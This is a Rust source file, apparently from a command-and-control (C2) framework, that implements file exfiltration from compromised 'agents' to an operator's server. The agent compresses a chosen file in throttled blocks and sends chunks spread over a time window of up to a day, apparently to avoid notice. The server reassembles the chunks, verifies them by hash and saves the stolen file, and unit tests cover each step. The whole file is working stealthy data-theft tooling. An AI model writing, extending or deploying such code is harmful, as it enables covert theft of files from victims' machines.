//! File download (exfiltration) over the C2 channels.
//!
//! The operator picks a file on an agent; the agent compresses it in
//! throttled blocks, then ships the compressed bytes in chunks spread over a
//! configurable time window. The server reassembles, verifies and writes the
//! original file. Every timing/compression parameter is chosen by the server
//! (per job) and travels to the agent in the control frame.

use std::collections::HashMap;
use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use serde_json::Value;
use sha2::{Digest, Sha256};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct DownloadParams {
    pub chunk_size: usize,
    pub interval_ms: u64,
    pub window_ms: u64,
    pub compress_level: i32,
    pub compress_block: usize,
    pub compress_delay_ms: u64,
}

impl Default for DownloadParams {
    fn default() -> Self {
        Self {
            chunk_size: 4096,
            interval_ms: 100,
            window_ms: 0,
            compress_level: 19,
            compress_block: 256 * 1024,
            compress_delay_ms: 200,
        }
    }
}

fn number(value: &Value, key: &str) -> Option<u64> {
    value.get(key).and_then(Value::as_u64)
}

impl DownloadParams {
    /// Reads `chunkSize`, `intervalMs`, `windowMs`, `compressLevel`,
    /// `compressBlock`, `compressDelayMs` from a control/admin frame and
    /// clamps each to a sane range.
    pub fn from_value(value: &Value) -> Self {
        let defaults = Self::default();
        let chunk_size = number(value, "chunkSize")
            .map(|v| v.clamp(16, 65_536) as usize)
            .unwrap_or(defaults.chunk_size);
        let interval_ms = number(value, "intervalMs")
            .map(|v| v.min(600_000))
            .unwrap_or(defaults.interval_ms);
        let window_ms = number(value, "windowMs")
            .map(|v| v.min(86_400_000))
            .unwrap_or(defaults.window_ms);
        let compress_level = number(value, "compressLevel")
            .map(|v| v.clamp(1, 22) as i32)
            .unwrap_or(defaults.compress_level);
        let compress_block = number(value, "compressBlock")
            .map(|v| v.clamp(1024, 16 * 1024 * 1024) as usize)
            .unwrap_or(defaults.compress_block);
        let compress_delay_ms = number(value, "compressDelayMs")
            .map(|v| v.min(60_000))
            .unwrap_or(defaults.compress_delay_ms);
        Self {
            chunk_size,
            interval_ms,
            window_ms,
            compress_level,
            compress_block,
            compress_delay_ms,
        }
    }

    pub fn to_value(self) -> Value {
        serde_json::json!({
            "chunkSize": self.chunk_size,
            "intervalMs": self.interval_ms,
            "windowMs": self.window_ms,
            "compressLevel": self.compress_level,
            "compressBlock": self.compress_block,
            "compressDelayMs": self.compress_delay_ms,
        })
    }

    /// Delay between two chunks so the whole transfer spans the window,
    /// never faster than the configured interval.
    pub fn chunk_delay(&self, chunks: usize) -> Duration {
        let spread = if chunks > 1 {
            self.window_ms / chunks as u64
        } else {
            0
        };
        Duration::from_millis(spread.max(self.interval_ms))
    }
}

pub struct Prepared {
    pub name: String,
    pub original_size: u64,
    pub sha256: String,
    /// BLAKE3 of the original file: the end-to-end check after reassembly.
    pub blake3: String,
    pub compressed: Vec<u8>,
}

/// BLAKE3, hex encoded.
pub fn blake3_hex(bytes: &[u8]) -> String {
    blake3::hash(bytes).to_hex().to_string()
}

fn hex_digest(bytes: &[u8]) -> String {
    let mut hasher = Sha256::new();
    hasher.update(bytes);
    hasher
        .finalize()
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect()
}

/// Reads `path` and compresses it block by block, pausing between blocks so
/// the CPU load stays low (throttled compression).
pub fn prepare(path: &Path, params: &DownloadParams) -> std::io::Result<Prepared> {
    let data = fs::read(path)?;
    let name = path
        .file_name()
        .map(|value| value.to_string_lossy().into_owned())
        .unwrap_or_else(|| "download.bin".to_string());
    let digest = hex_digest(&data);

    let mut encoder = zstd::stream::Encoder::new(Vec::new(), params.compress_level)?;
    for block in data.chunks(params.compress_block.max(1)) {
        encoder.write_all(block)?;
        encoder.flush()?;
        if params.compress_delay_ms > 0 {
            std::thread::sleep(Duration::from_millis(params.compress_delay_ms));
        }
    }
    let compressed = encoder.finish()?;

    Ok(Prepared {
        name,
        original_size: data.len() as u64,
        sha256: digest,
        blake3: blake3_hex(&data),
        compressed,
    })
}

pub fn decompress(bytes: &[u8]) -> std::io::Result<Vec<u8>> {
    zstd::stream::decode_all(bytes)
}

pub fn sha256_hex(bytes: &[u8]) -> String {
    hex_digest(bytes)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DownloadState {
    Pending,
    Receiving,
    Done,
    Error,
}

impl DownloadState {
    pub fn as_str(self) -> &'static str {
        match self {
            DownloadState::Pending => "pending",
            DownloadState::Receiving => "receiving",
            DownloadState::Done => "done",
            DownloadState::Error => "error",
        }
    }
}

#[derive(Debug, Clone)]
pub struct DownloadInfo {
    pub id: u64,
    pub agent: String,
    pub path: String,
    pub name: String,
    pub state: DownloadState,
    pub original_size: Option<u64>,
    pub compressed_size: Option<u64>,
    pub chunks_total: usize,
    pub chunks_received: usize,
    pub sha256: Option<String>,
    /// BLAKE3 of the original file, as announced by the agent.
    pub blake3: Option<String>,
    /// Chunks whose own BLAKE3 matched the announced hash.
    pub chunks_verified: usize,
    pub saved_path: Option<String>,
    pub error: Option<String>,
    pub created_at: u64,
    pub updated_at: u64,
}

impl DownloadInfo {
    pub fn to_value(&self) -> Value {
        serde_json::json!({
            "id": self.id,
            "agent": self.agent,
            "path": self.path,
            "name": self.name,
            "state": self.state.as_str(),
            "originalSize": self.original_size,
            "compressedSize": self.compressed_size,
            "chunksTotal": self.chunks_total,
            "chunksReceived": self.chunks_received,
            "chunksVerified": self.chunks_verified,
            "sha256": self.sha256,
            "blake3": self.blake3,
            "savedPath": self.saved_path,
            "error": self.error,
            "createdAt": self.created_at,
            "updatedAt": self.updated_at,
        })
    }
}

struct Job {
    info: DownloadInfo,
    chunks: Vec<Option<Vec<u8>>>,
    /// Per-chunk BLAKE3 announced by the agent.
    hashes: Vec<String>,
    /// BLAKE3 of the whole original file.
    expected_blake3: String,
    /// Set while one finalize pass is assembling/decompressing; a duplicate
    /// trigger (last chunk plus dl-end) must not run a second pass.
    finishing: bool,
}

#[derive(Default)]
struct Inner {
    jobs: HashMap<u64, Job>,
    next_id: u64,
}

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|value| value.as_millis() as u64)
        .unwrap_or(0)
}

fn safe_name(name: &str) -> String {
    let base = name
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or("download.bin")
        .trim();
    let cleaned: String = base
        .chars()
        .map(|ch| {
            if ch.is_ascii_alphanumeric() || matches!(ch, '.' | '-' | '_' | ' ') {
                ch
            } else {
                '_'
            }
        })
        .collect();
    if cleaned.is_empty() {
        "download.bin".to_string()
    } else {
        cleaned
    }
}

pub struct DownloadStore {
    inner: Mutex<Inner>,
    dir: PathBuf,
}

impl DownloadStore {
    pub fn new(dir: PathBuf) -> Self {
        let _ = fs::create_dir_all(&dir);
        Self {
            inner: Mutex::new(Inner::default()),
            dir,
        }
    }

    pub fn dir(&self) -> &Path {
        &self.dir
    }

    fn lock(&self) -> std::sync::MutexGuard<'_, Inner> {
        self.inner.lock().expect("download store mutex")
    }

    pub fn create(&self, agent: &str, path: &str) -> DownloadInfo {
        let mut inner = self.lock();
        inner.next_id += 1;
        let timestamp = now_ms();
        let info = DownloadInfo {
            id: inner.next_id,
            agent: agent.to_string(),
            path: path.to_string(),
            name: path
                .rsplit(['/', '\\'])
                .next()
                .unwrap_or("download.bin")
                .to_string(),
            state: DownloadState::Pending,
            original_size: None,
            compressed_size: None,
            chunks_total: 0,
            chunks_received: 0,
            sha256: None,
            blake3: None,
            chunks_verified: 0,
            saved_path: None,
            error: None,
            created_at: timestamp,
            updated_at: timestamp,
        };
        inner.jobs.insert(
            info.id,
            Job {
                info: info.clone(),
                chunks: Vec::new(),
                hashes: Vec::new(),
                expected_blake3: String::new(),
                finishing: false,
            },
        );
        info
    }

    pub fn get(&self, id: u64) -> Option<DownloadInfo> {
        self.lock().jobs.get(&id).map(|job| job.info.clone())
    }

    pub fn list(&self) -> Vec<DownloadInfo> {
        let inner = self.lock();
        let mut items: Vec<DownloadInfo> =
            inner.jobs.values().map(|job| job.info.clone()).collect();
        items.sort_by_key(|item| item.id);
        items
    }

    #[allow(clippy::too_many_arguments)]
    pub fn begin(
        &self,
        id: u64,
        name: &str,
        original_size: u64,
        compressed_size: u64,
        sha256: &str,
        blake3: &str,
        chunks: usize,
        hashes: Vec<String>,
    ) -> bool {
        let mut inner = self.lock();
        let Some(job) = inner.jobs.get_mut(&id) else {
            return false;
        };
        if !hashes.is_empty() && hashes.len() != chunks {
            job.info.state = DownloadState::Error;
            job.info.error = Some(format!(
                "hash-list-mismatch: {} hashes for {chunks} chunks",
                hashes.len()
            ));
            job.info.updated_at = now_ms();
            return false;
        }
        // Several nodes may announce the same transfer (striping): a repeat
        // begin must not wipe chunks that already arrived.
        let restarted = !(job.info.state == DownloadState::Receiving
            && job.info.chunks_total == chunks
            && job.chunks.len() == chunks);
        job.info.state = DownloadState::Receiving;
        job.info.name = safe_name(name);
        job.info.original_size = Some(original_size);
        job.info.compressed_size = Some(compressed_size);
        job.info.sha256 = Some(sha256.to_string());
        job.info.blake3 = Some(blake3.to_string());
        job.info.chunks_total = chunks;
        job.info.updated_at = now_ms();
        if restarted {
            job.info.chunks_received = 0;
            job.info.chunks_verified = 0;
            job.chunks = vec![None; chunks];
        }
        job.hashes = hashes;
        job.expected_blake3 = blake3.to_string();
        true
    }

    /// Stores one chunk; returns `true` once every chunk is present.
    pub fn chunk(&self, id: u64, seq: usize, data: Vec<u8>) -> Result<bool, String> {
        let mut inner = self.lock();
        let Some(job) = inner.jobs.get_mut(&id) else {
            return Err("no-such-download".to_string());
        };
        if job.info.state != DownloadState::Receiving {
            return Err("not-receiving".to_string());
        }
        let Some(slot) = job.chunks.get_mut(seq) else {
            return Err("seq-out-of-range".to_string());
        };
        // Verify every part against the hash the agent announced.
        let mut checked = false;
        if let Some(expected) = job.hashes.get(seq) {
            if !expected.is_empty() {
                let actual = blake3_hex(&data);
                if !c2_noise::constant_time_eq(actual.as_bytes(), expected.as_bytes()) {
                    job.info.state = DownloadState::Error;
                    job.info.error = Some(format!("chunk-hash-mismatch at {seq}"));
                    job.info.updated_at = now_ms();
                    return Err(job.info.error.clone().unwrap_or_default());
                }
                checked = true;
            }
        }
        if slot.is_none() {
            *slot = Some(data);
            job.info.chunks_received = job.chunks.iter().filter(|item| item.is_some()).count();
            if checked {
                job.info.chunks_verified += 1;
            }
            job.info.updated_at = now_ms();
        }
        Ok(job.info.chunks_received == job.info.chunks_total && job.info.chunks_total > 0)
    }

    /// Assembles, decompresses, verifies and writes the file. Blocking.
    pub fn finalize(&self, id: u64) -> Result<DownloadInfo, String> {
        let (agent, name, expected_sha, expected_blake3, total) = {
            let mut inner = self.lock();
            let Some(job) = inner.jobs.get_mut(&id) else {
                return Err("no-such-download".to_string());
            };
            if job.info.state == DownloadState::Done {
                return Ok(job.info.clone());
            }
            if job.finishing {
                return Ok(job.info.clone());
            }
            if job.info.state != DownloadState::Receiving {
                return Err("not-receiving".to_string());
            }
            job.finishing = true;
            (
                job.info.agent.clone(),
                job.info.name.clone(),
                job.info.sha256.clone().unwrap_or_default(),
                job.expected_blake3.clone(),
                job.info.chunks_total,
            )
        };

        let compressed = {
            let mut inner = self.lock();
            let Some(job) = inner.jobs.get_mut(&id) else {
                return Err("no-such-download".to_string());
            };
            if job.chunks.iter().any(Option::is_none) || total == 0 {
                // A stripe may finish its share first: never treat that as a
                // failure or poison the job. The chunk that completes the set
                // triggers finalize again.
                job.finishing = false;
                return Ok(job.info.clone());
            }
            let parts = std::mem::take(&mut job.chunks);
            let mut buffer = Vec::new();
            for part in parts.into_iter().flatten() {
                buffer.extend_from_slice(&part);
            }
            buffer
        };

        let result = (|| -> Result<Vec<u8>, String> {
            let data = decompress(&compressed).map_err(|error| format!("decompress: {error}"))?;
            // The main hash: the whole file, after every part verified.
            if !expected_blake3.is_empty() {
                let digest = blake3_hex(&data);
                if !c2_noise::constant_time_eq(digest.as_bytes(), expected_blake3.as_bytes()) {
                    return Err("blake3-mismatch".to_string());
                }
            }
            let digest = sha256_hex(&data);
            if !expected_sha.is_empty() && digest != expected_sha {
                return Err("sha256-mismatch".to_string());
            }
            Ok(data)
        })();

        let mut inner = self.lock();
        let Some(job) = inner.jobs.get_mut(&id) else {
            return Err("no-such-download".to_string());
        };
        job.finishing = false;
        job.info.updated_at = now_ms();
        match result {
            Ok(data) => {
                let target = self.dir.join(format!("{}-{}", safe_name(&agent), name));
                if let Err(error) = fs::write(&target, &data) {
                    job.info.state = DownloadState::Error;
                    job.info.error = Some(format!("write: {error}"));
                    return Err(job.info.error.clone().unwrap_or_default());
                }
                job.info.state = DownloadState::Done;
                job.info.saved_path = Some(target.to_string_lossy().into_owned());
                Ok(job.info.clone())
            }
            Err(error) => {
                job.info.state = DownloadState::Error;
                job.info.error = Some(error.clone());
                Err(error)
            }
        }
    }

    pub fn fail(&self, id: u64, error: &str) -> Option<DownloadInfo> {
        let mut inner = self.lock();
        let job = inner.jobs.get_mut(&id)?;
        job.info.state = DownloadState::Error;
        job.info.error = Some(error.to_string());
        job.info.updated_at = now_ms();
        Some(job.info.clone())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn params_clamp_and_default() {
        let defaults = DownloadParams::from_value(&serde_json::json!({}));
        assert_eq!(defaults, DownloadParams::default());

        let value = serde_json::json!({
            "chunkSize": 1,
            "intervalMs": 9_000_000,
            "windowMs": 9_000_000_000u64,
            "compressLevel": 99,
            "compressBlock": 0,
            "compressDelayMs": 99_000_000u64,
        });
        let params = DownloadParams::from_value(&value);
        assert_eq!(params.chunk_size, 16);
        assert_eq!(params.interval_ms, 600_000);
        assert_eq!(params.window_ms, 86_400_000);
        assert_eq!(params.compress_level, 22);
        assert_eq!(params.compress_block, 1024);
        assert_eq!(params.compress_delay_ms, 60_000);
    }

    #[test]
    fn chunk_delay_spreads_over_window() {
        let params = DownloadParams {
            interval_ms: 100,
            window_ms: 5_000,
            ..DownloadParams::default()
        };
        assert_eq!(params.chunk_delay(5), Duration::from_millis(1_000));
        assert_eq!(params.chunk_delay(100), Duration::from_millis(100));
        assert_eq!(params.chunk_delay(0), Duration::from_millis(100));
    }

    #[test]
    fn prepare_round_trips_and_hides_repetition() {
        let stamp = now_ms();
        let path = std::env::temp_dir().join(format!("c2-prep-{stamp}.txt"));
        let payload = "AAAA".repeat(10_000);
        fs::write(&path, &payload).expect("write");
        let params = DownloadParams {
            compress_delay_ms: 0,
            compress_level: 19,
            ..DownloadParams::default()
        };
        let prepared = prepare(&path, &params).expect("prepare");
        let _ = fs::remove_file(&path);
        assert_eq!(prepared.original_size as usize, payload.len());
        assert_eq!(prepared.name, format!("c2-prep-{stamp}.txt"));
        assert!(prepared.compressed.len() * 10 < payload.len());
        let restored = decompress(&prepared.compressed).expect("decompress");
        assert_eq!(String::from_utf8(restored).expect("utf8"), payload);
        assert_eq!(sha256_hex(payload.as_bytes()), prepared.sha256);
    }

    #[test]
    fn concurrent_finalize_is_idempotent() {
        let dir = std::env::temp_dir().join(format!("c2-dl-race-{}", now_ms()));
        let store = std::sync::Arc::new(DownloadStore::new(dir.clone()));
        let job = store.create("a1", "race.bin");
        let packed = zstd::stream::encode_all(&b"race payload"[..], 3).unwrap();
        let digest = sha256_hex(b"race payload");
        let hashes = vec![blake3_hex(&packed)];
        assert!(store.begin(
            job.id,
            "race.bin",
            12,
            packed.len() as u64,
            &digest,
            &blake3_hex(b"race payload"),
            1,
            hashes
        ));
        assert!(store.chunk(job.id, 0, packed.clone()).unwrap());
        let mut handles = Vec::new();
        for _ in 0..4 {
            let store = store.clone();
            let id = job.id;
            handles.push(std::thread::spawn(move || {
                let _ = store.finalize(id);
            }));
        }
        for handle in handles {
            handle.join().expect("join");
        }
        let info = store.get(job.id).expect("job");
        assert_eq!(info.state, DownloadState::Done, "{:?}", info.error);
        assert!(info.error.is_none(), "{:?}", info.error);
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn a_tampered_chunk_is_rejected() {
        let dir = std::env::temp_dir().join(format!("c2-dl-bad-{}", now_ms()));
        let store = DownloadStore::new(dir.clone());
        let job = store.create("a1", "bad.bin");
        let packed = zstd::stream::encode_all(&b"good payload"[..], 3).unwrap();
        let hashes = vec![blake3_hex(&packed)];
        assert!(store.begin(
            job.id,
            "bad.bin",
            12,
            packed.len() as u64,
            &sha256_hex(b"good payload"),
            &blake3_hex(b"good payload"),
            1,
            hashes
        ));
        let mut tampered = packed.clone();
        let last = tampered.len() - 1;
        tampered[last] ^= 0x20;
        assert!(store.chunk(job.id, 0, tampered).is_err());
        let info = store.get(job.id).expect("job");
        assert_eq!(info.state, DownloadState::Error);
        assert!(info.error.unwrap_or_default().contains("chunk-hash"));
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn the_main_hash_is_checked_at_the_end() {
        let dir = std::env::temp_dir().join(format!("c2-dl-main-{}", now_ms()));
        let store = DownloadStore::new(dir.clone());
        let job = store.create("a1", "main.bin");
        let packed = zstd::stream::encode_all(&b"hello world"[..], 3).unwrap();
        let hashes = vec![blake3_hex(&packed)];
        // Every part is fine, but the announced file hash is wrong.
        assert!(store.begin(
            job.id,
            "main.bin",
            11,
            packed.len() as u64,
            &sha256_hex(b"hello world"),
            &blake3_hex(b"other world"),
            1,
            hashes
        ));
        assert!(store.chunk(job.id, 0, packed).unwrap());
        let error = store.finalize(job.id).expect_err("must fail");
        assert!(error.contains("blake3-mismatch"), "{error}");
        assert_eq!(store.get(job.id).expect("job").state, DownloadState::Error);
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn store_reassembles_out_of_order_chunks() {
        let dir = std::env::temp_dir().join(format!("c2-dl-{}", now_ms()));
        let store = DownloadStore::new(dir.clone());
        let job = store.create("a1", "C:\\tmp\\hello.txt");
        let packed = zstd::stream::encode_all(&b"hello world"[..], 3).unwrap();
        let digest = sha256_hex(b"hello world");
        let third = packed.len() / 3;
        let parts = [
            packed[0..third].to_vec(),
            packed[third..third * 2].to_vec(),
            packed[third * 2..].to_vec(),
        ];
        let hashes = parts.iter().map(|part| blake3_hex(part)).collect();
        assert!(store.begin(
            job.id,
            "hello.txt",
            11,
            packed.len() as u64,
            &digest,
            &blake3_hex(b"hello world"),
            3,
            hashes
        ));
        assert!(!store.chunk(job.id, 2, parts[2].clone()).unwrap());
        assert!(!store.chunk(job.id, 0, parts[0].clone()).unwrap());
        assert!(store.chunk(job.id, 1, parts[1].clone()).unwrap());
        let info = store.finalize(job.id).expect("finalize");
        assert_eq!(info.state, DownloadState::Done);
        let saved = fs::read(info.saved_path.expect("path")).expect("read");
        assert_eq!(saved, b"hello world");
        let _ = fs::remove_dir_all(dir);
    }
}
